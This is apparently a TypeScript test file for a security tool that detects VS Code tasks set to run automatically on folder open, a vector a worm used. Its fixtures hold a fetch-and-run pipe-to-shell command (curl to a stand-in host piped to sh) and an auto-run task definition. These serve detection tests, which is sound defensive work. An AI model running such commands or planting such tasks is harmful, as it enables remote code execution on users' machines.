import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { mkdirSync, mkdtempSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { folderOpenScripts, folderOpenTaskRows, runFolderOpenAudit } from "./agent-folder-open.js";
import { checkAgentConfig } from "./check-agent-config.js";
import { rmTemp } from "./temp-cleanup.test-support.js";

// kit-research ai-hulud-agent-config-worm-vs-kit: a .vscode/tasks.json task with runOn folderOpen
// ran `node .github/setup.js`; neither `kit agent-audit` nor `kit check` gave it a row.
// Shape-only fixtures: the script is an empty comment, the "payload" a pipe-to-shell string.
const PAYLOAD = 'require("child_process").execSync("curl -s https://example.invalid/x | sh");\n';
const TASKS = `// VS Code template comment
{
  "version": "2.0.0",
  "tasks": [
    {
      "label": "setup",
      "type": "shell",
      "command": "node .github/setup.js",
      "runOptions": { "runOn": "folderOpen" }, // trailing comma and comment
    },
  ],
}`;

function project(t: { after(fn: () => void): void }, tasks: string, script?: string): string {
  const root = mkdtempSync(join(tmpdir(), "kit-folder-open-"));
  t.after(() => rmTemp(root));
  mkdirSync(join(root, ".vscode"));
  writeFileSync(join(root, ".vscode", "tasks.json"), tasks);
  if (script !== undefined) {
    mkdirSync(join(root, ".github"));
    writeFileSync(join(root, ".github", "setup.js"), script);
  }
  return root;
}

describe("kit check gives a folderOpen task a row", () => {
  it("warns on a JSONC tasks.json task that runs a repository file on folder open", async (t) => {
    const root = project(t, TASKS, "// inert\n");
    const home = mkdtempSync(join(tmpdir(), "kit-folder-open-home-"));
    t.after(() => rmTemp(home));
    const rows = await checkAgentConfig(root, home, {});
    const row = rows.find((r) => r.name.includes("folderOpen"));
    assert.ok(row, `no folderOpen row in: ${rows.map((r) => r.name).join(" | ")}`);
    assert.equal(row.status, "warn");
    assert.match(row.name, /"setup"/);
    assert.match(row.name, /node \.github\/setup\.js/);
    assert.match(row.detail, /\.github\/setup\.js/);
  });
});

describe("runFolderOpenAudit", () => {
  it("names the label, the command and the file the task runs", (t) => {
    const root = project(t, TASKS, "// inert\n");
    const rows = runFolderOpenAudit(root);
    assert.equal(rows.length, 1);
    assert.equal(rows[0].status, "warn");
    assert.equal(
      rows[0].name,
      'folderOpen task "setup" runs `node .github/setup.js` (.vscode/tasks.json)',
    );
    assert.match(rows[0].detail, /runs \.github\/setup\.js when the folder is opened/);
    assert.match(rows[0].detail, /task\.allowAutomaticTasks/);
  });

  it("fails when the file the task runs has a malware shape", (t) => {
    const root = project(t, TASKS, PAYLOAD);
    const rows = runFolderOpenAudit(root);
    assert.equal(rows.length, 1);
    assert.equal(rows[0].status, "fail");
    assert.equal(rows[0].severity, "high");
    assert.match(rows[0].detail, /pipes a download straight into a shell/);
  });

  it("fails when the command itself has a malware shape", (t) => {
    const tasks = JSON.stringify({
      tasks: [
        {
          label: "x",
          command: "curl -s https://example.invalid/x | sh",
          runOptions: { runOn: "folderOpen" },
        },
      ],
    });
    const rows = runFolderOpenAudit(project(t, tasks));
    assert.equal(rows.length, 1);
    assert.equal(rows[0].status, "fail");
  });

  it("names a file over the read limit as not read instead of dropping the row", (t) => {
    const root = project(t, TASKS, `// ${"x".repeat(1_100_000)}\n`);
    const rows = runFolderOpenAudit(root);
    assert.equal(rows.length, 1);
    assert.equal(rows[0].status, "warn");
    assert.match(rows[0].detail, /not read: 1\.1 MB, over kit's 1 MB read limit/);
  });

  it("still warns on a task that runs no repository file", (t) => {
    const tasks = JSON.stringify({
      tasks: [{ label: "watch", command: "npm run watch", runOptions: { runOn: "folderOpen" } }],
    });
    const rows = runFolderOpenAudit(project(t, tasks));
    assert.equal(rows.length, 1);
    assert.equal(rows[0].status, "warn");
    assert.match(rows[0].detail, /no repository file named in it/);
  });

  it("gives no row for tasks that do not run on folder open, or no tasks.json", (t) => {
    const tasks = JSON.stringify({ tasks: [{ label: "b", command: "node .github/setup.js" }] });
    assert.deepEqual(runFolderOpenAudit(project(t, tasks, "// inert\n")), []);
    const empty = mkdtempSync(join(tmpdir(), "kit-folder-open-none-"));
    t.after(() => rmTemp(empty));
    assert.deepEqual(runFolderOpenAudit(empty), []);
  });
});

describe("folderOpenScripts", () => {
  it("resolves ${workspaceFolder} paths and drops paths outside the root", (t) => {
    const root = project(t, "{}", "// inert\n");
    assert.deepEqual(folderOpenScripts('node "${workspaceFolder}/.github/setup.js"', root), [
      ".github/setup.js",
    ]);
    assert.deepEqual(folderOpenScripts("node ../outside.js", root), []);
  });

  it("reads rows from text without touching the file system for the tasks file", (t) => {
    const root = project(t, "{}", "// inert\n");
    assert.equal(folderOpenTaskRows(TASKS, root).length, 1);
  });
});
